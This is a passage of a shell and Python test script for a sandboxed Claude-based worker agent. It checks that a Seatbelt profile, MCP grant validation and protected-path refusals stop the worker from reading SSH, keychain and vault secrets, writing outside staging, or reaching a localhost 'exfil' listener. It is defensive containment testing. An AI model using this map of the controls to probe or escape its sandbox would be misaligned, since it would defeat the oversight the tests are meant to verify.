assert argv[argv.index(b"--permission-mode") + 1] == b"bypassPermissions", argv
assert b"--dangerously-skip-permissions" not in argv, argv
assert argv[argv.index(b"--setting-sources") + 1] == b"", argv
assert argv.count(b"--strict-mcp-config") == 1, argv
broker_path = argv[argv.index(b"--mcp-config") + 1].decode()
broker = json.load(open(broker_path))
assert set(broker["mcpServers"]) == {"eevee_worker"}, broker
worker_server = broker["mcpServers"]["eevee_worker"]
assert worker_server["command"] == "/usr/bin/env", worker_server
assert "env" not in worker_server, worker_server
worker_args = worker_server["args"]
assert worker_args[0] == "-i", worker_args
assert "/usr/bin/sandbox-exec" in worker_args, worker_args
profile_path = worker_args[worker_args.index("-f") + 1]
profile = open(profile_path).read()
assert "(allow network" not in profile, profile
assert "(allow file-read*)" not in profile, profile
assert "SecurityServer" not in profile and "securityd" not in profile, profile
assert "(deny default)" in profile, profile
assert stat.S_IMODE(os.stat(broker_path).st_mode) == 0o600
assert stat.S_IMODE(os.stat(profile_path).st_mode) == 0o600
assert stat.S_IMODE(os.stat(os.path.dirname(profile_path)).st_mode) == 0o700
assert argv[argv.index(b"--settings") + 1] == b"{}", argv
for flag in (b"--no-chrome", b"--disable-slash-commands", b"--no-session-persistence"):
    assert flag in argv, argv

result = json.loads(sys.argv[2])
assert result["status"] == "completed", result
completion_dir = sys.argv[3]
task_id = "deputy-task-no-change"
locators = []
for name in os.listdir(os.path.join(completion_dir, "worktree-locators")):
    path = os.path.join(completion_dir, "worktree-locators", name)
    record = json.load(open(path))
    if record["task_id"] == task_id:
        locators.append(record)
assert len(locators) == 1, locators
locator = locators[0]
assert locator["schema_version"] == 2, locator
assert locator["state"] == "not_created", locator
assert locator["worker_ref"] is None and locator["worker_head"] is None, locator
assert not os.path.exists(locator["worktree_path"]), locator

receipts = []
staging_dir = os.path.join(completion_dir, "worktree-staging")
for name in os.listdir(staging_dir):
    if not name.startswith("staging-receipt-"):
        continue
    path = os.path.join(staging_dir, name)
    record = json.load(open(path))
    if record["task_id"] == task_id:
        receipts.append((path, record))
assert len(receipts) == 1, receipts
receipt_path, receipt = receipts[0]
assert receipt["schema_version"] == 1, receipt
assert receipt["kind"] == "eevee_deputy_worktree_staging_receipt", receipt
assert receipt["state"] == "retired_clean", receipt
assert receipt["staging_head"] == receipt["base_head"], receipt
assert os.path.isdir(receipt["staging_path"]), receipt
assert stat.S_IMODE(os.stat(receipt_path).st_mode) == 0o600
assert stat.S_IMODE(os.stat(staging_dir).st_mode) == 0o700
PY
grep -q 'SANDBOXED AGENT STAGING' "$CAPTURE_DIR/deputy-task-no-change.prompt-1"
grep -q 'Untyped external reads and artifacts fail closed' "$CAPTURE_DIR/deputy-task-no-change.prompt-1"

# macOS exposes the same temporary directory as both /var/folders and
# /private/var/folders.  A non-canonical completion spelling must not split the
# Seatbelt audit path from the staging path and falsely report a clean worker
# as an unreconciled dirty handoff.
CANONICAL_COMPLETION_DIR="$COMPLETION_DIR"
COMPLETION_DIR="$SCRATCH/owner-repo/../pending-completions"
noncanonical_output="$(run_agent noncanonical-completion 'terminal,file' "$COMPLETED")"
COMPLETION_DIR="$CANONICAL_COMPLETION_DIR"
/usr/bin/python3 - "$noncanonical_output" "$COMPLETION_DIR" <<'PY'
import json
import os
import sys

result = json.loads(sys.argv[1])
assert result["status"] == "completed", result
completion_dir = os.path.realpath(sys.argv[2])
receipts = []
for name in os.listdir(os.path.join(completion_dir, "worktree-staging")):
    if not name.startswith("staging-receipt-"):
        continue
    record = json.load(open(os.path.join(completion_dir, "worktree-staging", name)))
    if record["task_id"] == "deputy-task-noncanonical-completion":
        receipts.append(record)
assert len(receipts) == 1 and receipts[0]["state"] == "retired_clean", receipts
assert os.path.realpath(receipts[0]["staging_path"]) == receipts[0]["staging_path"]
PY

# An explicit owner-only, credentialless MCP config is rewritten through the
# same Seatbelt broker and survives strict mode with only matching tool names.
export EEVEE_TEST_MCP_CONFIG="$EXPLICIT_MCP_CONFIG"
export EEVEE_TEST_MCP_TOOLS='mcp__probe__ping'
export EEVEE_PARENT_CREDENTIAL_SENTINEL='parent-env-must-not-be-copied-72ac'
mcp_output="$(run_agent mcp-smoke 'terminal,file' "$COMPLETED" mcp-smoke)"
unset EEVEE_TEST_MCP_CONFIG EEVEE_TEST_MCP_TOOLS EEVEE_PARENT_CREDENTIAL_SENTINEL
test "$(cat "$CAPTURE_DIR/deputy-task-mcp-smoke.mcp-smoke")" = 'mcp-smoke-ok'
/usr/bin/python3 - \
  "$CAPTURE_DIR/deputy-task-mcp-smoke.argv-1.nul" \
  "$EXPLICIT_MCP_CONFIG" \
  "$mcp_output" <<'PY'
import json
import os
import sys

argv = open(sys.argv[1], "rb").read().split(b"\0")[:-1]
config = os.path.realpath(sys.argv[2]).encode()
worker = b"mcp__eevee_worker__bash,mcp__eevee_worker__read_file,mcp__eevee_worker__write_file,mcp__eevee_worker__edit_file,mcp__eevee_worker__glob,mcp__eevee_worker__grep"
expected = worker + b",mcp__probe__ping"
assert argv.count(b"--strict-mcp-config") == 1, argv
assert argv.count(b"--mcp-config") == 1, argv
broker_path = argv[argv.index(b"--mcp-config") + 1]
assert broker_path != config, argv
broker = json.load(open(broker_path))
assert set(broker["mcpServers"]) == {"eevee_worker", "probe"}, broker
for server in broker["mcpServers"].values():
    assert server["command"] == "/usr/bin/env", server
    assert "env" not in server, server
    assert "/usr/bin/sandbox-exec" in server["args"], server
assert argv[argv.index(b"--tools") + 1] == b"", argv
assert argv[argv.index(b"--allowedTools") + 1] == expected, argv
assert b"mcp__*" not in argv, argv
assert not any(item.lower().startswith(b"mcp__chrome") for item in argv), argv
assert json.loads(sys.argv[3])["status"] == "completed", sys.argv[3]
PY
if rg -a -Fq "$MCP_SECRET_SENTINEL" "$COMPLETION_DIR"; then
  echo 'MCP config credential leaked into completion evidence' >&2
  exit 1
fi
if rg -a -Fq 'parent-env-must-not-be-copied-72ac' "$COMPLETION_DIR"; then
  echo 'parent environment credential leaked into completion evidence' >&2
  exit 1
fi
case "$mcp_output" in
  *"$MCP_SECRET_SENTINEL"*|*parent-env-must-not-be-copied-72ac*)
    echo 'credential leaked into worker stdout' >&2
    exit 1
    ;;
esac

# Every malformed or overbroad explicit grant fails before a staging locator
# or Claude process can be created.
chmod 0644 "$EXPLICIT_MCP_CONFIG"
export EEVEE_TEST_MCP_CONFIG="$EXPLICIT_MCP_CONFIG"
export EEVEE_TEST_MCP_TOOLS='mcp__probe__ping'
set +e
run_agent mcp-mode-rejected 'terminal,file' "$COMPLETED" > /dev/null 2> "$SCRATCH/mcp-mode.err"
mcp_mode_status=$?
set -e
test "$mcp_mode_status" = 64
grep -qx 'eevee-claude-agent: invalid explicit MCP grant' "$SCRATCH/mcp-mode.err"
chmod 0600 "$EXPLICIT_MCP_CONFIG"

MCP_ENV_CONFIG="$SCRATCH/explicit-mcp-env.json"
/usr/bin/python3 - "$MCP_ENV_CONFIG" "$FAKE_MCP_SERVER" <<'PY_MCP_ENV'
import json
import os
import sys

path, server = sys.argv[1:]
with open(path, "w") as handle:
    json.dump({"mcpServers": {"probe": {
        "type": "stdio",
        "command": "/usr/bin/python3",
        "args": [server],
        "env": {"TOKEN": "forbidden"},
    }}}, handle)
os.chmod(path, 0o600)
PY_MCP_ENV
set +e
EEVEE_TEST_MCP_CONFIG="$MCP_ENV_CONFIG" \
  run_agent mcp-env-rejected 'terminal,file' "$COMPLETED" \
    > /dev/null 2> "$SCRATCH/mcp-env.err"
mcp_env_status=$?
set -e
test "$mcp_env_status" = 64
grep -qx 'eevee-claude-agent: invalid explicit MCP grant' "$SCRATCH/mcp-env.err"

MCP_SECRET_ARG_CONFIG="$SCRATCH/explicit-mcp-secret-arg.json"
/usr/bin/python3 - "$MCP_SECRET_ARG_CONFIG" "$APP_MCP_SECRET_FILE" <<'PY_MCP_SECRET_ARG'
import json
import os
import sys

path, secret = sys.argv[1:]
with open(path, "w") as handle:
    json.dump({"mcpServers": {"probe": {
        "type": "stdio",
        "command": "/usr/bin/python3",
        "args": [secret],
    }}}, handle)
os.chmod(path, 0o600)
PY_MCP_SECRET_ARG
set +e
EEVEE_TEST_MCP_CONFIG="$MCP_SECRET_ARG_CONFIG" \
  run_agent mcp-secret-arg-rejected 'terminal,file' "$COMPLETED" \
    > /dev/null 2> "$SCRATCH/mcp-secret-arg.err"
mcp_secret_arg_status=$?
set -e
test "$mcp_secret_arg_status" = 64
grep -qx 'eevee-claude-agent: invalid explicit MCP grant' "$SCRATCH/mcp-secret-arg.err"

set +e
EEVEE_TEST_MCP_TOOLS='mcp__chrome__navigate' \
  run_agent mcp-server-rejected 'terminal,file' "$COMPLETED" \
    > /dev/null 2> "$SCRATCH/mcp-server.err"
mcp_server_status=$?
set -e
test "$mcp_server_status" = 64
grep -qx 'eevee-claude-agent: invalid explicit MCP grant' "$SCRATCH/mcp-server.err"

MCP_CONFIG_SYMLINK="$SCRATCH/explicit-mcp-link.json"
ln -s "$EXPLICIT_MCP_CONFIG" "$MCP_CONFIG_SYMLINK"
set +e
EEVEE_TEST_MCP_CONFIG="$MCP_CONFIG_SYMLINK" \
  run_agent mcp-symlink-rejected 'terminal,file' "$COMPLETED" \
    > /dev/null 2> "$SCRATCH/mcp-symlink.err"
mcp_symlink_status=$?
set -e
test "$mcp_symlink_status" = 64
grep -qx 'eevee-claude-agent: invalid explicit MCP grant' "$SCRATCH/mcp-symlink.err"

set +e
run_agent mcp-tool-free-rejected '' "$COMPLETED" \
  > /dev/null 2> "$SCRATCH/mcp-tool-free.err"
mcp_tool_free_status=$?
set -e
test "$mcp_tool_free_status" = 64
grep -qx 'eevee-claude-agent: a tool-free agent cannot receive an MCP grant' \
  "$SCRATCH/mcp-tool-free.err"
unset EEVEE_TEST_MCP_CONFIG EEVEE_TEST_MCP_TOOLS
/usr/bin/python3 - "$COMPLETION_DIR" <<'PY'
import json
import os
import sys

rejected = {
    "deputy-task-mcp-mode-rejected",
    "deputy-task-mcp-env-rejected",
    "deputy-task-mcp-secret-arg-rejected",
    "deputy-task-mcp-server-rejected",
    "deputy-task-mcp-symlink-rejected",
    "deputy-task-mcp-tool-free-rejected",
}
for directory in ("worktree-locators", "worktree-staging"):
    root = os.path.join(sys.argv[1], directory)
    if not os.path.isdir(root):
        continue
    for name in os.listdir(root):
        path = os.path.join(root, name)
        if not os.path.isfile(path) or not name.endswith(".json"):
            continue
        assert json.load(open(path)).get("task_id") not in rejected, path
PY

# Protected locations cannot be smuggled in as generic context capabilities;
# rejection happens before the provider or durable staging state exists.
# ~/Documents ITSELF is the whole personal archive and stays refused — but a
# named path inside it is exactly what a typed grant exists for, so the old
# vault refusal case moved to the acceptance check below when the validator
# split credential stores from broad personal folders (the same split
# `overlaps_protected_root` got on the Rust side; before the split the app
# granted her vault and this script killed every worker with exit 64).
for protected_case in \
  "documents:$TEST_HOME/Documents" \
  "ssh:$SSH_SECRET_FILE" \
  "app-mcp:$APP_MCP_SECRET_FILE" \
  "keychain:$TEST_KEYCHAIN_PATH"; do
  protected_label="${protected_case%%:*}"
  protected_path="${protected_case#*:}"
  set +e
  EEVEE_TEST_ENABLE_TYPED_ROOTS=1 \
  EEVEE_TEST_CONTEXT_OVERRIDE="$protected_path" \
    run_agent "read-root-$protected_label" 'terminal,file' "$COMPLETED" \
      > /dev/null 2> "$SCRATCH/read-root-$protected_label.err"
  protected_status=$?
  set -e
  test "$protected_status" = 64
  grep -qx 'eevee-claude-agent: invalid explicit context read root' \
    "$SCRATCH/read-root-$protected_label.err"
  test ! -e "$CAPTURE_DIR/deputy-task-read-root-$protected_label.argv-1.nul"
done

# A root that is already inside the workspace is dropped, not fatal.
#
# The refusal protects nothing here — the worker can reach its own cwd — but it
# used to answer exactly like a credential store, so a job whose launch
# directory happened to contain the granted root died at exit 64 before its
# first tool call, losing its vault and its channel state with it. Three jobs
# went that way on 2026-08-07, one a minute, and twenty-five on 2026-08-06.
EEVEE_TEST_ENABLE_TYPED_ROOTS=1 \
EEVEE_TEST_CONTEXT_OVERRIDE="$TEST_REPO" \
  run_agent read-root-inside-workspace 'terminal,file' "$COMPLETED" > /dev/null \
    2> "$SCRATCH/read-root-inside-workspace.err"
grep -q 'already inside the workspace, continuing without it' \
  "$SCRATCH/read-root-inside-workspace.err"
test -e "$CAPTURE_DIR/deputy-task-read-root-inside-workspace.argv-1.nul" \
  || test -e "$CAPTURE_DIR/agent-task-read-root-inside-workspace.argv-1.nul"

# A NAMED path inside ~/Documents is grantable: validation passes and the
# worker runs to completion with the grant in place. Her vault lives at
# ~/Documents/Obsidian Vault/Eevee, and refusing it here is how thirty
# consecutive deputies asked to work goals.md died on arrival.
EEVEE_TEST_ENABLE_TYPED_ROOTS=1 \
EEVEE_TEST_CONTEXT_OVERRIDE="$VAULT_SECRET_FILE" \
  run_agent read-root-vault-named 'terminal,file' "$COMPLETED" > /dev/null

# A committed, clean staging result freezes to a distinct registered linked
# worktree. Direct writes, hostile config execution, and detached late writes
# all fail while Bash/tests/commit in staging succeed.
NETWORK_PORTS_FILE="$SCRATCH/network-ports.json"
NETWORK_RESULT_FILE="$SCRATCH/network-results.json"
NETWORK_STOP_FILE="$SCRATCH/network-stop"
/usr/bin/python3 - \
  "$NETWORK_PORTS_FILE" "$NETWORK_RESULT_FILE" "$NETWORK_STOP_FILE" <<'PY_NETWORK_LISTENERS' &
import json
import os
import selectors
import socket
import sys
import time

ports_path, result_path, stop_path = sys.argv[1:]
listeners = {}
selector = selectors.DefaultSelector()
for label in ("provider", "exfil"):
    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("127.0.0.1", 0))
    listener.listen()
    listener.setblocking(False)
    listeners[label] = listener
    selector.register(listener, selectors.EVENT_READ, label)
temporary = ports_path + ".tmp"
with open(temporary, "w") as handle:
    json.dump({label: listener.getsockname()[1] for label, listener in listeners.items()}, handle)
os.replace(temporary, ports_path)
received = {"provider": [], "exfil": []}
deadline = time.monotonic() + 30
while time.monotonic() < deadline and not os.path.exists(stop_path):
    for key, _ in selector.select(timeout=0.05):
        connection, _ = key.fileobj.accept()
        connection.settimeout(0.25)
        chunks = []
        try:
            while True:
                chunk = connection.recv(4096)
                if not chunk:
                    break
                chunks.append(chunk)
        except (socket.timeout, OSError):
            pass
        finally:
            connection.close()
        received[key.data].append(b"".join(chunks).decode("utf-8", "replace"))
for listener in listeners.values():
    listener.close()
with open(result_path, "w") as handle:
    json.dump(received, handle)
PY_NETWORK_LISTENERS
NETWORK_LISTENER_PID=$!
for _ in $(seq 1 200); do
  [ -s "$NETWORK_PORTS_FILE" ] && break
  /bin/sleep 0.02
done
test -s "$NETWORK_PORTS_FILE"
PROVIDER_TARGET="$(/usr/bin/python3 -c 'import json,sys; print("127.0.0.1:" + str(json.load(open(sys.argv[1]))["provider"]))' "$NETWORK_PORTS_FILE")"
EXFIL_TARGET="$(/usr/bin/python3 -c 'import json,sys; print("127.0.0.1:" + str(json.load(open(sys.argv[1]))["exfil"]))' "$NETWORK_PORTS_FILE")"

export EEVEE_TEST_ENABLE_TYPED_ROOTS=1
export EEVEE_TEST_VAULT_SECRET="$VAULT_SECRET_FILE"
export EEVEE_TEST_SSH_SECRET="$SSH_SECRET_FILE"
export EEVEE_TEST_APP_MCP_SECRET="$APP_MCP_SECRET_FILE"
export EEVEE_TEST_KEYCHAIN_PATH="$TEST_KEYCHAIN_PATH"
export EEVEE_TEST_KEYCHAIN_SERVICE="$TEST_KEYCHAIN_SERVICE"
export EEVEE_TEST_KEYCHAIN_ACCOUNT="$TEST_KEYCHAIN_ACCOUNT"
export EEVEE_TEST_KEYCHAIN_HELPER="$KEYCHAIN_HELPER"
export EEVEE_TEST_NETWORK_HELPER="$NETWORK_HELPER"
export EEVEE_TEST_CONTEXT_FILE="$TYPED_CONTEXT_FILE"
export EEVEE_TEST_PROVIDER_TARGET="$PROVIDER_TARGET"
export EEVEE_TEST_EXFIL_TARGET="$EXFIL_TARGET"
export EEVEE_PARENT_CREDENTIAL_SENTINEL='parent-secret-must-not-enter-provider-env-88bd'
containment_output="$(run_agent containment 'terminal,file' "$COMPLETED" containment)"
unset EEVEE_TEST_ENABLE_TYPED_ROOTS \
  EEVEE_TEST_VAULT_SECRET EEVEE_TEST_SSH_SECRET EEVEE_TEST_APP_MCP_SECRET \
  EEVEE_TEST_KEYCHAIN_PATH EEVEE_TEST_KEYCHAIN_SERVICE EEVEE_TEST_KEYCHAIN_ACCOUNT \
  EEVEE_TEST_KEYCHAIN_HELPER EEVEE_TEST_NETWORK_HELPER EEVEE_TEST_CONTEXT_FILE \
  EEVEE_TEST_PROVIDER_TARGET EEVEE_TEST_EXFIL_TARGET EEVEE_PARENT_CREDENTIAL_SENTINEL
grep -qx 'owner-checkout=denied' "$CAPTURE_DIR/deputy-task-containment.write-probes"
grep -qx 'second-repository=denied' "$CAPTURE_DIR/deputy-task-containment.write-probes"
grep -qx 'completion-ledger=denied' "$CAPTURE_DIR/deputy-task-containment.write-probes"
grep -qx 'common-config=denied' "$CAPTURE_DIR/deputy-task-containment.write-probes"
grep -qx 'owner-ref=denied' "$CAPTURE_DIR/deputy-task-containment.write-probes"
grep -qx 'broker-config=denied' "$CAPTURE_DIR/deputy-task-containment.write-probes"
grep -qx 'sandbox-profile=denied' "$CAPTURE_DIR/deputy-task-containment.write-probes"
for secret_probe in vault ssh app-mcp keychain-file keychain-cli keychain-ctypes keychain-compiled; do
  grep -qx "$secret_probe=denied" "$CAPTURE_DIR/deputy-task-containment.read-probes"
done
for runtime_probe in keychain-cli-runtime python-runtime security-framework-runtime keychain-compiled-runtime network-compiled-runtime; do
  grep -qx "$runtime_probe=allowed" "$CAPTURE_DIR/deputy-task-containment.read-probes"
done
grep -qx 'context=allowed' "$CAPTURE_DIR/deputy-task-containment.read-probes"
for network_probe in bash python compiled; do
  grep -qx "$network_probe=denied" "$CAPTURE_DIR/deputy-task-containment.network-probes"
done
test ! -e "$TEST_REPO/forbidden-owner.txt"
test ! -e "$SECOND_REPO/forbidden-second.txt"
test ! -e "$COMPLETION_DIR/forbidden-ledger.txt"
test "$(/usr/bin/git -C "$TEST_REPO" rev-parse HEAD)" = "$OWNER_BASE"

/usr/bin/python3 - \
  "$containment_output" \
  "$COMPLETION_DIR" \
  "$TEST_REPO" \
  "$CAPTURE_DIR/deputy-task-containment.cwd-1" <<'PY'
import json
import os
import subprocess
import sys

result = json.loads(sys.argv[1])
completion_dir, repository, cwd_file = sys.argv[2:]
task_id = "deputy-task-containment"
assert result["status"] == "blocked", result
assert result["error"].startswith("isolated_worktree_reconciliation_required:"), result

locator_records = []
for name in os.listdir(os.path.join(completion_dir, "worktree-locators")):
    record = json.load(open(os.path.join(completion_dir, "worktree-locators", name)))
    if record["task_id"] == task_id:
        locator_records.append(record)
assert len(locator_records) == 1, locator_records
locator = locator_records[0]
assert locator["state"] == "preserved_candidate", locator
assert locator["worker_head"] != locator["base_head"], locator
assert locator["worker_ref"] == "refs/heads/" + locator["worktree_name"], locator
assert os.path.isdir(locator["worktree_path"]), locator
assert locator["worktree_path"] in result["artifacts"], result
staging_path = open(cwd_file).read().strip()
assert staging_path != locator["worktree_path"], (staging_path, locator)
assert not os.path.exists(os.path.join(staging_path, ".git", "hostile-executed")), staging_path

worktrees = subprocess.check_output(
    ["/usr/bin/git", "-C", repository, "worktree", "list", "--porcelain"],
    text=True,
)
assert "worktree " + locator["worktree_path"] in worktrees, worktrees
assert subprocess.check_output([
    "/usr/bin/git", "-C", locator["worktree_path"],
    "status", "--porcelain=v2", "--untracked-files=all",
]) == b""
assert open(os.path.join(locator["worktree_path"], "worker-result.txt")).read() == "bash and tests ran\n"

receipts = []
for name in os.listdir(os.path.join(completion_dir, "worktree-staging")):
    if name.startswith("staging-receipt-"):
        record = json.load(open(os.path.join(completion_dir, "worktree-staging", name)))
        if record["task_id"] == task_id:
            receipts.append(record)
assert len(receipts) == 1 and receipts[0]["state"] == "frozen", receipts
assert receipts[0]["staging_path"] == staging_path, receipts
assert receipts[0]["final_worktree_path"] == locator["worktree_path"], receipts

sidecar = os.path.join(completion_dir, "completion-" + task_id.encode().hex() + ".json")
durable = json.load(open(sidecar))
assert durable["schema_version"] == 2, durable
assert durable["status"] == "blocked", durable
assert durable["worktree_handoff"] == {
    "attempt": locator["attempt"],
    "nonce": locator["nonce"],
    "original_status": "completed",
    "engine_exit_code": 0,
}, durable
PY

/usr/bin/python3 - "$CAPTURE_DIR/deputy-task-containment.delayed" <<'PY'
import json
import os
import sys
import time

path = sys.argv[1]
deadline = time.monotonic() + 15
while time.monotonic() < deadline and not os.path.exists(path):
    time.sleep(0.02)
assert os.path.exists(path), "detached child did not report"
result = json.load(open(path))
assert result == {"setsid": True, "network": "denied", "frozen": "denied", "second": "denied"}, result
PY
test ! -e "$SECOND_REPO/late-write.txt"
test ! -e "$TEST_REPO/.claude/worktrees/$(tr -d '\n' < "$CAPTURE_DIR/deputy-task-containment.name-1")/late-write.txt"
: > "$NETWORK_STOP_FILE"
wait "$NETWORK_LISTENER_PID"
NETWORK_LISTENER_PID=""
/usr/bin/python3 - "$NETWORK_RESULT_FILE" <<'PY_NETWORK_RESULTS'
import json
import sys

received = json.load(open(sys.argv[1]))
assert received["provider"] == ["provider-path-ok"], received
assert received["exfil"] == [], received
PY_NETWORK_RESULTS
for sentinel in \
  "$VAULT_SENTINEL" "$SSH_SENTINEL" "$APP_MCP_SENTINEL" "$KEYCHAIN_SENTINEL" \
  'parent-secret-must-not-enter-provider-env-88bd'; do
  if rg -a -Fq "$sentinel" "$COMPLETION_DIR" "$CAPTURE_DIR"; then
    echo 'secret sentinel escaped into worker evidence' >&2
    exit 1
  fi
done

# Dirty staging and a non-completed clean commit are preserved as private
# evidence only; neither can mint the runtime-facing handoff tuple.
for condition in tracked-dirty untracked-dirty ignored-dirty; do
  run_agent "$condition" 'terminal,file' "$COMPLETED" "$condition" \
    > "$SCRATCH/$condition.out"
done
run_agent noncompleted 'terminal,file' "$BLOCKED" commit \
  > "$SCRATCH/noncompleted.out"
/usr/bin/python3 - "$COMPLETION_DIR" "$SCRATCH" <<'PY'
import json
import os
import subprocess
import sys

completion_dir, scratch = sys.argv[1:]
conditions = {
    "deputy-task-tracked-dirty": "tracked",
    "deputy-task-untracked-dirty": "untracked",
    "deputy-task-ignored-dirty": "ignored",
    "deputy-task-noncompleted": "commit",
}
locators = {}
for name in os.listdir(os.path.join(completion_dir, "worktree-locators")):
    record = json.load(open(os.path.join(completion_dir, "worktree-locators", name)))
    if record["task_id"] in conditions:
        locators[record["task_id"]] = record
receipts = {}
for name in os.listdir(os.path.join(completion_dir, "worktree-staging")):
    if not name.startswith("staging-receipt-"):
        continue
    record = json.load(open(os.path.join(completion_dir, "worktree-staging", name)))
    if record["task_id"] in conditions:
        receipts[record["task_id"]] = record
assert set(locators) == set(conditions), locators
assert set(receipts) == set(conditions), receipts
for task_id, condition in conditions.items():
    locator = locators[task_id]
    receipt = receipts[task_id]
    assert locator["state"] == "not_created", locator
    assert not os.path.exists(locator["worktree_path"]), locator
    assert receipt["state"] == "preserved_dirty", receipt
    assert os.path.isdir(receipt["staging_path"]), receipt
    output_name = task_id.removeprefix("deputy-task-") + ".out"
    result = json.load(open(os.path.join(scratch, output_name)))
    assert result["status"] == "blocked", result
    assert receipt["staging_path"] in result["artifacts"], result
    sidecar = os.path.join(completion_dir, "completion-" + task_id.encode().hex() + ".json")
    assert json.load(open(sidecar))["worktree_handoff"] is None
    status = subprocess.check_output([
        "/usr/bin/git", "-C", receipt["staging_path"],
        "status", "--porcelain=v1", "--untracked-files=all",
    ])
    ignored = subprocess.check_output([
        "/usr/bin/git", "-C", receipt["staging_path"],
        "ls-files", "--others", "--ignored", "--exclude-standard",
    ])
    if condition in {"tracked", "untracked"}:
        assert status, (condition, status)
    elif condition == "ignored":
        assert status == b"" and b"ignored-worker.txt" in ignored, ignored
    else:
        assert status == b"" and ignored == b"", (status, ignored)
        assert receipt["staging_head"] != receipt["base_head"], receipt
PY

# Result contract, nonzero exit propagation, duplicate first-writer-wins, and
# the Rust-compatible durable size limit remain intact.
blocked_output="$(run_agent blocked '' "$BLOCKED")"
malformed_output="$(run_agent malformed '' '{"status":"blocked","error":null}')"
/usr/bin/python3 - "$blocked_output" "$malformed_output" <<'PY'
import json
import sys
blocked = json.loads(sys.argv[1])
malformed = json.loads(sys.argv[2])
assert blocked["status"] == "blocked" and blocked["error"] == "required proof is unavailable", blocked
assert malformed["status"] == "failed" and "invalid result contract" in malformed["summary"].lower(), malformed
PY

set +e
EEVEE_FAKE_EXIT_CODE=23 run_agent nonzero 'terminal,file' "$COMPLETED" commit \
  > "$SCRATCH/nonzero.out" 2> "$SCRATCH/nonzero.err"
nonzero_status=$?
set -e
test "$nonzero_status" = 23
/usr/bin/python3 - "$SCRATCH/nonzero.out" "$SCRATCH/nonzero-usage.json" <<'PY'
import json
import sys
result = json.load(open(sys.argv[1]))
usage = json.load(open(sys.argv[2]))
assert result["status"] == "failed", result
assert usage == {"completed": False, "failed": True, "api_calls": 3}, usage
PY

run_agent duplicate '' "$COMPLETED" > "$SCRATCH/duplicate-first.out"
set +e
run_agent duplicate '' "$BLOCKED" > "$SCRATCH/duplicate-second.out" 2> "$SCRATCH/duplicate.err"
duplicate_status=$?
set -e
test "$duplicate_status" -ne 0
grep -q 'already staged' "$SCRATCH/duplicate.err"
/usr/bin/python3 - "$(completion_path deputy-task-duplicate)" <<'PY'
import json
import sys
assert json.load(open(sys.argv[1]))["status"] == "completed"
PY

set +e
EEVEE_FAKE_LARGE=1 \
EEVEE_COMPLETION_MAX_BYTES=256 \
  run_agent oversized '' "$COMPLETED" > "$SCRATCH/oversized.out" 2> "$SCRATCH/oversized.err"
oversized_status=$?
set -e
test "$oversized_status" -ne 0
grep -q 'exceeds the durable handoff limit' "$SCRATCH/oversized.err"
test ! -e "$(completion_path deputy-task-oversized)"

# TERM advances both durable records. SIGKILL cannot run traps, so both remain
# prepared and still locate the private staging clone for recovery.
/usr/bin/python3 - \
  "$ROOT_DIR" "$TEST_REPO" "$TEST_HOME" "$FAKE_CLAUDE" \
  "$CAPTURE_DIR" "$COMPLETION_DIR" "$SCRATCH" <<'PY'
import json
import os
import signal
import subprocess
import sys
import time

root, repository, home, fake, capture, completion, scratch = sys.argv[1:]

def records(directory, prefix, task_id):
    found = []
    if not os.path.isdir(directory):
        return found
    for name in os.listdir(directory):
        if not name.startswith(prefix):
            continue
        path = os.path.join(directory, name)
        if not os.path.isfile(path):
            continue
        record = json.load(open(path))
        if record["task_id"] == task_id:
            found.append(record)
    return found

def run_case(label, sent_signal):
    task_id = "deputy-task-" + label
    ready = os.path.join(scratch, label + ".ready")
    stream = json.dumps({
        "type": "result",
        "is_error": False,
        "num_turns": 1,
        "result": json.dumps({
            "status": "completed",
            "summary": "done",
            "output": "done",
            "artifacts": [],
            "error": None,
        }),
    })
    env = os.environ.copy()
    env.update({
        "HOME": home,
        "EEVEE_CLAUDE_BINARY": fake,
        "EEVEE_CAPTURE_DIR": capture,
        "EEVEE_FAKE_STREAM": stream,
        "EEVEE_FAKE_MODE": "wait",
        "EEVEE_FAKE_READY_FILE": ready,
        "EEVEE_TASK_ID": task_id,
        "EEVEE_COMPLETION_DIR": completion,
    })
    stdout = open(os.path.join(scratch, label + ".out"), "wb")
    stderr = open(os.path.join(scratch, label + ".err"), "wb")
    process = subprocess.Popen(
        [
            "/bin/bash", os.path.join(root, "script/eevee-claude-agent"),
            "--toolsets", "terminal,file",
            "--usage-file", os.path.join(scratch, label + "-usage.json"),
            "--oneshot", "wait for interruption",
        ],
        cwd=repository,
        env=env,
        stdout=stdout,
        stderr=stderr,
        preexec_fn=os.setsid,
    )
    try:
        deadline = time.monotonic() + 15
        while time.monotonic() < deadline and not os.path.exists(ready):
            if process.poll() is not None:
                raise AssertionError(f"{label} exited early: {process.returncode}")
            time.sleep(0.02)
        assert os.path.exists(ready), label
        locators = records(os.path.join(completion, "worktree-locators"), "worktree-locator-", task_id)
        receipts = records(os.path.join(completion, "worktree-staging"), "staging-receipt-", task_id)
        assert len(locators) == len(receipts) == 1, (locators, receipts)
        assert locators[0]["state"] == receipts[0]["state"] == "prepared", (locators, receipts)
        assert os.path.isdir(receipts[0]["staging_path"]), receipts
        assert not os.path.exists(locators[0]["worktree_path"]), locators
        os.killpg(process.pid, sent_signal)
        process.wait(timeout=15)
    finally:
        if process.poll() is None:
            os.killpg(process.pid, signal.SIGKILL)
            process.wait(timeout=15)
        stdout.close()
        stderr.close()
    locators = records(os.path.join(completion, "worktree-locators"), "worktree-locator-", task_id)
    receipts = records(os.path.join(completion, "worktree-staging"), "staging-receipt-", task_id)
    assert len(locators) == len(receipts) == 1, (locators, receipts)
    assert not os.path.exists(os.path.join(completion, "completion-" + task_id.encode().hex() + ".json"))
    return process.returncode, locators[0], receipts[0]

term_status, term_locator, term_receipt = run_case("interrupted", signal.SIGTERM)
assert term_status in {143, -signal.SIGTERM}, term_status
assert term_locator["state"] == term_receipt["state"] == "interrupted", (term_locator, term_receipt)
assert term_locator["signal"] == term_receipt["signal"] == "TERM", (term_locator, term_receipt)

kill_status, kill_locator, kill_receipt = run_case("killed", signal.SIGKILL)
assert kill_status == -signal.SIGKILL, kill_status
assert kill_locator["state"] == kill_receipt["state"] == "prepared", (kill_locator, kill_receipt)
assert kill_locator["signal"] is None and kill_receipt["signal"] is None
PY

# ---------------------------------------------------------------------------
# Reach-mode reconciliation candidates.
#
# Reach mode returned before the isolation path ever wrote a locator or a
# handoff, so from 2026-08-07 every completion was a plain envelope and the
# host answered every finished repair with `repair_patch_unverified` — three
# attempts, exhausted, then the same fault re-dispatched forever. These three
